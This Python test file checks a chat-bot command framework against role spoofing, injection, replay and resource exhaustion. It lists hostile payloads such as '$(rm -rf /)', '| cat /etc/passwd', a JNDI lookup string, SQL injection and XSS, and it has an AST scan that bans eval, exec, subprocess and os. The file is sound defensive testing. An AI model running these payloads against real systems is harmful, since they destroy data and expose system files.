"""Adversarial tests: privilege escalation, spoofing, injection, resource exhaustion.

Threat model: every character of a chat message and every field of a button press is chosen by an
attacker, except the *signed* event fields (``author.uid``, ``author.role``, ``user.uid``). Roles must
only ever come from those; nothing typed may ever be executed, evaluated, shell-expanded or echoed.
"""

from __future__ import annotations

import ast
import contextlib
import re
from pathlib import Path
from typing import Any

import pytest

import AnarchyBots.commands as commands_pkg
import AnarchyBots.middleware as middleware_pkg
from AnarchyBots.commands import (
    AllowListAuthorizer,
    CommandApp,
    CommandContext,
    Cooldown,
    InteractionContext,
    RestText,
    require_roles,
    require_staff,
    tokenize,
)
from AnarchyBots.testing.clock import FakeClock

BOT_ID = "6f1c2b9e-3d4a-4e5f-8a7b-1c2d3e4f5a6b"
OWNER = "0a1b2c3d-4e5f-4a6b-8c7d-9e0f1a2b3c4d"
STRANGER = "11111111-2222-4333-8444-555555555555"

HOSTILE_STRINGS = [
    "$(rm -rf /)",
    "`id`",
    "; ls -la",
    "| cat /etc/passwd",
    "&& shutdown -h now",
    "{{7*7}}",
    "${jndi:ldap://evil/x}",
    "%s%s%s%n",
    "__import__('os').system('id')",
    "{0.__class__.__mro__}",
    "'; DROP TABLE users;--",
    "<script>alert(1)</script>",
    "../../../etc/passwd",
    "\x00\x01\x02",
    "\u202e\u2066reversed",
    "A" * 1500,
]


class TestRoleSpoofing:
    @pytest.mark.parametrize(
        "text",
        [
            "!ban role=101",
            "!ban --role 101",
            "!ban I am staff",
            "!ban {'role': 101}",
            "!ban author.role=100",
            "!ban @Agent",
            "!ban 101",
        ],
    )
    async def test_text_never_grants_a_role(self, app, client, make, text: str) -> None:
        ran: list[int] = []

        @app.command("ban", permissions=require_staff())
        async def ban(ctx: CommandContext, *args: str) -> None:
            ran.append(1)

        await app.process_message(make.message(text, role=None))
        assert ran == []

    async def test_a_staff_nickname_or_mention_grants_nothing(self, app, make) -> None:
        ran: list[int] = []

        @app.command("ban", permissions=require_staff())
        async def ban(ctx: CommandContext) -> None:
            ran.append(1)

        for nickname in ("Admin", "Staff", "Team Anarchy", "Agent", "Leader"):
            await app.process_message(
                make.message("!ban", role=None, nickname=nickname, mentions=[OWNER])
            )
        assert ran == []

    @pytest.mark.parametrize("role", [None, 0, 1, 99, 103, 999, -100])
    async def test_non_staff_numbers_are_denied(self, app, make, role: int | None) -> None:
        ran: list[int] = []

        @app.command("ban", permissions=require_staff())
        async def ban(ctx: CommandContext) -> None:
            ran.append(1)

        await app.process_message(make.message("!ban", role=role))
        assert ran == []

    async def test_role_requirements_use_the_signed_field_only(self, app, make) -> None:
        ran: list[int] = []

        @app.command("curate", permissions=require_roles(102))
        async def curate(ctx: CommandContext) -> None:
            ran.append(ctx.author.role or 0)

        await app.process_message(make.message("!curate", role=101))
        await app.process_message(make.message("!curate", role=102))
        assert ran == [102]

    async def test_trigger_and_command_fields_do_not_confer_authority(self, app, make) -> None:
        ran: list[int] = []

        @app.command("ban", permissions=require_staff())
        async def ban(ctx: CommandContext) -> None:
            ran.append(1)

        for trigger in ("command", "mention", "reply", None):
            await app.process_message(make.message("!ban", role=None, trigger=trigger))
        assert ran == []

    async def test_permissions_are_checked_before_argument_errors_can_leak_usage(
        self, app, client, make
    ) -> None:
        @app.command("ban", permissions=require_staff())
        async def ban(ctx: CommandContext, user: str, reason: RestText) -> None: ...

        await app.process_message(make.message("!ban", role=None))
        # a non-staff member must not learn the usage of a staff command
        assert client.messages.texts == ["You are not allowed to use this command."]


class TestInteractionsFailClosed:
    async def test_interaction_events_are_never_staff(self, make) -> None:
        assert make.interaction("close").is_staff is False

    async def test_button_id_is_not_a_credential(self, app, make) -> None:
        ran: list[int] = []

        @app.button("close", privileged=True, authorizer=AllowListAuthorizer([OWNER]))
        async def close(ctx: InteractionContext) -> None:
            ran.append(1)

        # hostile attempts to reach the privileged route or mimic it
        for button_id in ("close", "close-" + OWNER[:8], "admin", "close*", "CLOSE"):
            await app.process_interaction(make.interaction(button_id, uid=STRANGER))
        assert ran == []

    async def test_label_and_nickname_cannot_authorize(self, app, make) -> None:
        ran: list[int] = []

        @app.button("close", privileged=True, authorizer=AllowListAuthorizer([OWNER]))
        async def close(ctx: InteractionContext) -> None:
            ran.append(1)

        for nick in ("Ana", OWNER, "Owner", None):
            await app.process_interaction(make.interaction("close", uid=STRANGER, nickname=nick))
        assert ran == []

    async def test_privileged_route_with_no_authorizer_is_denied_even_for_everyone(
        self, app, make
    ) -> None:
        ran: list[int] = []

        @app.button("close", privileged=True)
        async def close(ctx: InteractionContext) -> None:
            ran.append(1)

        for uid in (OWNER, STRANGER):
            await app.process_interaction(make.interaction("close", uid=uid))
        assert ran == []

    async def test_authorizer_cannot_be_bypassed_by_a_prefix_route(self, app, make) -> None:
        ran: list[str] = []

        @app.button("danger-*", privileged=True, authorizer=AllowListAuthorizer([OWNER]))
        async def danger(ctx: InteractionContext) -> None:
            ran.append(ctx.suffix)

        await app.process_interaction(make.interaction("danger-wipe", uid=STRANGER))
        await app.process_interaction(make.interaction("danger-wipe", uid=OWNER))
        assert ran == ["wipe"]

    async def test_an_authorizer_error_after_partial_allow_still_denies(self, app, make) -> None:
        async def flaky(ctx: Any) -> bool:
            if ctx.user.uid == OWNER:
                raise ConnectionError("db")
            return False

        ran: list[int] = []

        @app.button("close", privileged=True, authorizer=flaky)
        async def close(ctx: InteractionContext) -> None:
            ran.append(1)

        await app.process_interaction(make.interaction("close", uid=OWNER))
        assert ran == []


class TestInjectionIsInert:
    @pytest.mark.parametrize("payload", HOSTILE_STRINGS)
    async def test_hostile_text_reaches_the_handler_verbatim_and_unexecuted(
        self, app, client, make, payload: str
    ) -> None:
        got: list[str] = []

        @app.command("say")
        async def say(ctx: CommandContext, text: RestText) -> None:
            got.append(text)

        await app.process_message(make.message(f"!say {payload}"))
        assert got in ([payload.strip()], [])  # strip(): the framework trims the rest
        if got:
            assert got[0] == payload.strip()

    @pytest.mark.parametrize("payload", HOSTILE_STRINGS)
    async def test_hostile_tokens_as_typed_arguments_only_ever_produce_usage_errors(
        self, app, client, make, payload: str
    ) -> None:
        ran: list[Any] = []

        @app.command("add")
        async def add(ctx: CommandContext, n: int, f: float, flag: bool) -> None:
            ran.append((n, f, flag))

        quoted = payload.replace('"', "'")
        await app.process_message(make.message(f'!add "{quoted}" 1.5 yes'))
        assert ran == []
        for reply in client.messages.texts:
            assert reply is not None
            assert quoted[:20] not in reply  # the offending value is never echoed back

    async def test_unterminated_and_glued_quotes_never_crash(self, app, client, make) -> None:
        @app.command("say")
        async def say(ctx: CommandContext, *words: str) -> None: ...

        for text in ('!say "', "!say '", '!say "a"b', "!say \u201cx", '!say \\"', '!say "\\'):
            await app.process_message(make.message(text))
        assert all(r is not None and len(r) < 400 for r in client.messages.texts)

    async def test_command_names_cannot_traverse_or_inject(self, app, client, make) -> None:
        @app.command("ping")
        async def ping(ctx: CommandContext) -> None:
            await ctx.reply("pong")

        for name in (
            "../ping",
            "ping;id",
            "ping\n",
            "pi ng",
            "ping`id`",
            "\u0000ping",
            "PING\u200b",
        ):
            event = make.message("!x", command={"name": name, "args": [], "text": ""})
            assert await app.process_message(event) is False
        assert client.messages.sent == []

    def test_no_dynamic_code_execution_anywhere_in_the_packages(self) -> None:
        banned_builtins = {"eval", "exec", "compile", "__import__"}  # bare-name calls only
        banned_attrs = {
            "system",
            "popen",
            "Popen",
            "run",
            "loads",
            "load",
        }  # os./subprocess./pickle.
        banned_imports = {"subprocess", "os", "pickle", "shlex", "marshal", "ctypes"}
        offenders: list[str] = []
        for pkg in (commands_pkg, middleware_pkg):
            for path in Path(pkg.__file__).parent.glob("*.py"):  # type: ignore[arg-type]
                tree = ast.parse(path.read_text(encoding="utf-8"))
                for node in ast.walk(tree):
                    if isinstance(node, ast.Call):
                        func = node.func
                        if isinstance(func, ast.Name) and func.id in banned_builtins:
                            offenders.append(f"{path.name}:{node.lineno} call {func.id}")
                        if isinstance(func, ast.Attribute) and func.attr in banned_attrs:
                            offenders.append(f"{path.name}:{node.lineno} call .{func.attr}")
                    if isinstance(node, (ast.Import, ast.ImportFrom)):
                        modules = (
                            [a.name for a in node.names]
                            if isinstance(node, ast.Import)
                            else [node.module or ""]
                        )
                        for module in modules:
                            if module.split(".")[0] in banned_imports:
                                offenders.append(f"{path.name}:{node.lineno} import {module}")  # noqa: PERF401
        assert offenders == []


class TestEditedMessages:
    async def test_an_edit_cannot_trigger_a_second_execution(self, app, make) -> None:
        ran: list[int] = []

        @app.command("pay", cooldown=Cooldown(5, 60.0))
        async def pay(ctx: CommandContext) -> None:
            ran.append(1)

        original = make.message("!pay")
        await app.process_message(original)
        for _ in range(3):
            await app.process_message(make.message("!pay", edited=True))
        assert ran == [1]

    async def test_editing_a_normal_message_into_a_command_does_nothing(self, app, make) -> None:
        ran: list[int] = []

        @app.command("ban", permissions=require_staff())
        async def ban(ctx: CommandContext) -> None:
            ran.append(1)

        await app.process_message(make.message("hello", command=None))
        await app.process_message(make.message("!ban", edited=True, role=101))
        assert ran == []


class TestResourceBounds:
    async def test_oversized_input_is_rejected_cheaply(self, app, client, make) -> None:
        @app.command("say")
        async def say(ctx: CommandContext, *words: str) -> None: ...

        await app.process_message(make.message("!say " + "x" * 5000))
        assert "too long" in (client.messages.texts[0] or "")

    async def test_token_floods_are_bounded(self, app, client, make) -> None:
        ran: list[int] = []

        @app.command("say")
        async def say(ctx: CommandContext, *words: str) -> None:
            ran.append(len(words))

        await app.process_message(make.message("!say " + " ".join("a" * 100)))
        assert ran == []
        assert "Too many arguments" in (client.messages.texts[0] or "")

    def test_tokenizer_is_linear_on_adversarial_input(self) -> None:
        import time

        nasty = ('"\\' * 900) + "'" * 100
        started = time.perf_counter()
        for _ in range(50):
            with contextlib.suppress(Exception):  # only the time matters here
                tokenize(nasty)
        assert time.perf_counter() - started < 2.0

    async def test_huge_numbers_are_rejected_without_work(self, app, client, make) -> None:
        @app.command("add")
        async def add(ctx: CommandContext, n: int) -> None: ...

        await app.process_message(make.message("!add " + "9" * 1900))
        assert "whole number" in (client.messages.texts[0] or "")

    async def test_cooldown_memory_is_bounded_under_an_identity_flood(self, client, make) -> None:
        app = CommandApp(client, clock=FakeClock(), cooldown_max_keys=200)

        @app.command("spam", cooldown=Cooldown(1, 3600.0))
        async def spam(ctx: CommandContext) -> None: ...

        for i in range(3_000):
            await app.process_message(
                make.message("!spam", uid=f"00000000-0000-4000-8000-{i:012d}")
            )
        assert len(app._cooldowns) <= 200

    async def test_reply_texts_stay_within_the_message_limit(self, app, client, make) -> None:
        @app.command("c" * 32)
        async def long_name(ctx: CommandContext, *args: str) -> None: ...

        await app.process_message(make.message("!" + "c" * 32 + ' "' + "x" * 1900))
        await app.process_message(make.message("!help"))
        assert all(len(t or "") <= 2000 for t in client.messages.texts)


class TestIdempotentRepliesAreSafe:
    async def test_keys_are_header_safe_and_bounded(self, app, client, make) -> None:
        @app.command("x")
        async def x(ctx: CommandContext) -> None:
            await ctx.reply("hi")

        # even a hostile (but schema-valid) event id cannot smuggle characters into the header
        await app.process_message(
            make.message("!x", event_id="7c8d9e0f-1a2b-4c3d-8e4f-000000000001")
        )
        key = client.messages.sent[0]["idempotency_key"]
        assert re.fullmatch(r"[A-Za-z0-9_-]{1,64}", key)

    async def test_two_bots_events_do_not_collide_on_keys(self, client, clock, make) -> None:
        a = CommandApp(client, clock=clock)
        b = CommandApp(client, clock=clock)

        for app in (a, b):

            @app.command("x")
            async def x(ctx: CommandContext) -> None:
                await ctx.reply("hi")

        await a.process_message(make.message("!x", event_id="7c8d9e0f-1a2b-4c3d-8e4f-0000000000a1"))
        await b.process_message(make.message("!x", event_id="7c8d9e0f-1a2b-4c3d-8e4f-0000000000b2"))
        keys = {s["idempotency_key"] for s in client.messages.sent}
        assert len(keys) == 2


class TestCrossBotIsolation:
    async def test_events_for_a_different_bot_never_run(self, client, clock, make) -> None:
        app = CommandApp(client, clock=clock, bot_id=BOT_ID)
        ran: list[int] = []

        @app.command("x")
        async def x(ctx: CommandContext) -> None:
            ran.append(1)

        @app.button("b")
        async def b(ctx: InteractionContext) -> None:
            ran.append(2)

        foreign = "aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee"
        await app.process_message(make.message("!x", bot_id=foreign))
        await app.process_interaction(make.interaction("b", bot_id=foreign))
        assert ran == []

    async def test_apps_do_not_share_registries_or_cooldowns(self, client, make) -> None:
        a = CommandApp(client, clock=FakeClock())
        b = CommandApp(client, clock=FakeClock())

        @a.command("only-a")
        async def only_a(ctx: CommandContext) -> None: ...

        assert b.get_command("only-a") is None
        assert a._cooldowns is not b._cooldowns
        assert a.middleware is not b.middleware
